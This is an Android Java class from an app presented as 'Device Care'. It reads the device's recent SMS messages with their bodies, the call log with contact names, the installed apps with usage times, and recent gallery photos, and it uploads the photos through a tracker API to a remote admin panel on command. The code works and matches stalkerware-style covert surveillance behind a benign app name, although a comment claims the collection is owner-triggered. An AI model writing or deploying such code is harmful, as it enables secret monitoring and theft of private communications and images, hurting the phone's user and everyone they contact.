package com.nurlab.devicecare;

import android.Manifest;
import android.app.AppOpsManager;
import android.app.usage.UsageStats;
import android.app.usage.UsageStatsManager;
import android.content.ContentResolver;
import android.content.Context;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.os.Process;
import android.provider.CallLog;
import android.provider.MediaStore;
import android.provider.Telephony;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.util.ArrayList;
import java.util.Collections;
import java.util.Comparator;
import java.util.HashMap;
import java.util.List;
import java.util.Map;

/**
 * Collects phone data for the admin panel: SMS, call logs, installed apps and
 * usage stats, and recent gallery images. Data is only collected and uploaded
 * when the device owner triggers the matching remote command.
 */
public final class DataCollector {
    private DataCollector() {}

    private static final int MAX_SMS = 60;
    private static final int MAX_CALLS = 60;
    private static final int MAX_APPS = 120;

    public static JSONObject collectSms(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_SMS)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_SMS permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    Telephony.Sms._ID,
                    Telephony.Sms.ADDRESS,
                    Telephony.Sms.BODY,
                    Telephony.Sms.DATE,
                    Telephony.Sms.TYPE,
                    Telephony.Sms.READ
            };
            try (Cursor c = cr.query(Telephony.Sms.CONTENT_URI, proj, null, null, Telephony.Sms.DATE + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_SMS) {
                        JSONObject it = new JSONObject();
                        it.put("address", c.getString(1) == null ? "" : c.getString(1));
                        it.put("body", c.getString(2) == null ? "" : c.getString(2));
                        it.put("date", c.getLong(3));
                        it.put("type", smsType(c.getInt(4)));
                        it.put("read", c.getInt(5) == 1);
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String smsType(int type) {
        switch (type) {
            case Telephony.Sms.MESSAGE_TYPE_INBOX:
                return "inbox";
            case Telephony.Sms.MESSAGE_TYPE_SENT:
                return "sent";
            case Telephony.Sms.MESSAGE_TYPE_DRAFT:
                return "draft";
            case Telephony.Sms.MESSAGE_TYPE_OUTBOX:
                return "outbox";
            case Telephony.Sms.MESSAGE_TYPE_FAILED:
                return "failed";
            case Telephony.Sms.MESSAGE_TYPE_QUEUED:
                return "queued";
            default:
                return "other";
        }
    }

    public static JSONObject collectCallLog(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray items = new JSONArray();
        try {
            if (!PermissionHelper.granted(ctx, Manifest.permission.READ_CALL_LOG)) {
                out.put("items", items);
                out.put("count", 0);
                out.put("error", "READ_CALL_LOG permission not granted");
                return out;
            }
            ContentResolver cr = ctx.getContentResolver();
            String[] proj = {
                    CallLog.Calls._ID,
                    CallLog.Calls.NUMBER,
                    CallLog.Calls.CACHED_NAME,
                    CallLog.Calls.TYPE,
                    CallLog.Calls.DURATION,
                    CallLog.Calls.DATE
            };
            try (Cursor c = cr.query(CallLog.Calls.CONTENT_URI, proj, null, null, CallLog.Calls.DATE + " DESC")) {
                if (c != null) {
                    while (c.moveToNext() && items.length() < MAX_CALLS) {
                        JSONObject it = new JSONObject();
                        it.put("number", c.getString(1) == null ? "" : c.getString(1));
                        it.put("name", c.getString(2) == null ? "" : c.getString(2));
                        it.put("type", callType(c.getInt(3)));
                        it.put("duration", c.getLong(4));
                        it.put("date", c.getLong(5));
                        items.put(it);
                    }
                }
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("items", items);
            out.put("count", items.length());
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String callType(int type) {
        switch (type) {
            case CallLog.Calls.INCOMING_TYPE:
                return "incoming";
            case CallLog.Calls.OUTGOING_TYPE:
                return "outgoing";
            case CallLog.Calls.MISSED_TYPE:
                return "missed";
            case CallLog.Calls.VOICEMAIL_TYPE:
                return "voicemail";
            case CallLog.Calls.REJECTED_TYPE:
                return "rejected";
            case CallLog.Calls.BLOCKED_TYPE:
                return "blocked";
            default:
                return "other";
        }
    }

    public static boolean hasUsageAccess(Context ctx) {
        try {
            AppOpsManager appOps = (AppOpsManager) ctx.getSystemService(Context.APP_OPS_SERVICE);
            if (appOps == null) {
                return false;
            }
            int mode;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                mode = appOps.unsafeCheckOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), ctx.getPackageName());
            } else {
                mode = appOps.checkOpNoThrow(AppOpsManager.OPSTR_GET_USAGE_STATS, Process.myUid(), ctx.getPackageName());
            }
            return mode == AppOpsManager.MODE_ALLOWED;
        } catch (Throwable t) {
            return false;
        }
    }

    public static JSONObject collectApps(Context ctx) {
        JSONObject out = new JSONObject();
        JSONArray apps = new JSONArray();
        boolean usage = hasUsageAccess(ctx);
        int totalInstalled = 0;
        try {
            PackageManager pm = ctx.getPackageManager();
            Map<String, UsageStats> stats = new HashMap<>();
            if (usage) {
                try {
                    UsageStatsManager usm = (UsageStatsManager) ctx.getSystemService(Context.USAGE_STATS_SERVICE);
                    long now = System.currentTimeMillis();
                    List<UsageStats> list = usm != null
                            ? usm.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, now - 24L * 60L * 60L * 1000L, now)
                            : null;
                    if (list != null) {
                        for (UsageStats us : list) {
                            if (us == null || us.getPackageName() == null) {
                                continue;
                            }
                            UsageStats prev = stats.get(us.getPackageName());
                            if (prev == null || us.getTotalTimeInForeground() > prev.getTotalTimeInForeground()) {
                                stats.put(us.getPackageName(), us);
                            }
                        }
                    }
                } catch (Throwable ignored) {
                }
            }
            List<ApplicationInfo> installed = pm.getInstalledApplications(0);
            List<JSONObject> rows = new ArrayList<>();
            for (ApplicationInfo ai : installed) {
                try {
                    if (ctx.getPackageName().equals(ai.packageName)) {
                        continue;
                    }
                    JSONObject it = new JSONObject();
                    it.put("name", String.valueOf(pm.getApplicationLabel(ai)));
                    it.put("package", ai.packageName);
                    it.put("system", (ai.flags & ApplicationInfo.FLAG_SYSTEM) != 0);
                    UsageStats us = stats.get(ai.packageName);
                    it.put("foreground_ms", us != null ? us.getTotalTimeInForeground() : 0L);
                    it.put("last_used", us != null ? us.getLastTimeUsed() : 0L);
                    rows.add(it);
                } catch (Throwable ignored) {
                }
            }
            Collections.sort(rows, new Comparator<JSONObject>() {
                @Override
                public int compare(JSONObject a, JSONObject b) {
                    long fa = a.optLong("foreground_ms", 0L);
                    long fb = b.optLong("foreground_ms", 0L);
                    if (fa != fb) {
                        return Long.compare(fb, fa);
                    }
                    long la = a.optLong("last_used", 0L);
                    long lb = b.optLong("last_used", 0L);
                    if (la != lb) {
                        return Long.compare(lb, la);
                    }
                    return a.optString("name", "").compareToIgnoreCase(b.optString("name", ""));
                }
            });
            totalInstalled = rows.size();
            int n = Math.min(rows.size(), MAX_APPS);
            for (int i = 0; i < n; i++) {
                apps.put(rows.get(i));
            }
        } catch (Throwable t) {
            try {
                out.put("error", t.getClass().getSimpleName() + ": " + t.getMessage());
            } catch (Throwable ignored) {
            }
        }
        try {
            out.put("usage_access", usage);
            out.put("apps", apps);
            out.put("count", apps.length());
            out.put("total_installed", totalInstalled);
        } catch (Throwable ignored) {
        }
        return out;
    }

    public static boolean hasImagePermission(Context ctx) {
        if (Build.VERSION.SDK_INT >= 33) {
            return PermissionHelper.granted(ctx, Manifest.permission.READ_MEDIA_IMAGES);
        }
        return PermissionHelper.granted(ctx, Manifest.permission.READ_EXTERNAL_STORAGE);
    }

    /**
     * Uploads the newest gallery images as resized JPEGs.
     * Returns {uploaded, found}.
     */
    public static int[] uploadGallery(Context ctx, int commandId, int limit) throws Exception {
        if (!hasImagePermission(ctx)) {
            throw new IllegalStateException("Photos permission not granted (allow Photos / Storage in Device Care)");
        }
        int max = Math.max(1, Math.min(30, limit));
        int found = 0;
        int uploaded = 0;
        ContentResolver cr = ctx.getContentResolver();
        String[] proj = {MediaStore.Images.Media._ID};
        try (Cursor c = cr.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                proj,
                null,
                null,
                MediaStore.Images.Media.DATE_ADDED + " DESC")) {
            if (c == null) {
                return new int[]{0, 0};
            }
            while (c.moveToNext() && found < max) {
                found++;
                long id = c.getLong(0);
                Uri uri = Uri.withAppendedPath(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, String.valueOf(id));
                File tmp = null;
                try {
                    Bitmap bmp = decodeSampled(ctx, uri, 1280);
                    if (bmp == null) {
                        continue;
                    }
                    tmp = new File(ctx.getCacheDir(), "gallery_" + id + "_" + System.currentTimeMillis() + ".jpg");
                    try (FileOutputStream fos = new FileOutputStream(tmp)) {
                        bmp.compress(Bitmap.CompressFormat.JPEG, 80, fos);
                    }
                    bmp.recycle();
                    String url = TrackerApi.uploadMedia(ctx, tmp, "image/jpeg", "gallery", commandId);
                    if (url != null && !url.isEmpty()) {
                        uploaded++;
                    }
                } catch (Throwable ignored) {
                } finally {
                    if (tmp != null && tmp.exists()) {
                        //noinspection ResultOfMethodCallIgnored
                        tmp.delete();
                    }
                }
            }
        }
        return new int[]{uploaded, found};
    }

    private static Bitmap decodeSampled(Context ctx, Uri uri, int maxDim) {
        try {
            BitmapFactory.Options bounds = new BitmapFactory.Options();
            bounds.inJustDecodeBounds = true;
            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                if (is == null) {
                    return null;
                }
                BitmapFactory.decodeStream(is, null, bounds);
            }
            int w = bounds.outWidth;
            int h = bounds.outHeight;
            if (w <= 0 || h <= 0) {
                return null;
            }
            int sample = 1;
            while (Math.max(w, h) / sample > maxDim) {
                sample *= 2;
            }
            BitmapFactory.Options opts = new BitmapFactory.Options();
            opts.inSampleSize = sample;
            try (InputStream is = ctx.getContentResolver().openInputStream(uri)) {
                if (is == null) {
                    return null;
                }
                return BitmapFactory.decodeStream(is, null, opts);
            }
        } catch (Throwable t) {
            return null;
        }
    }
}
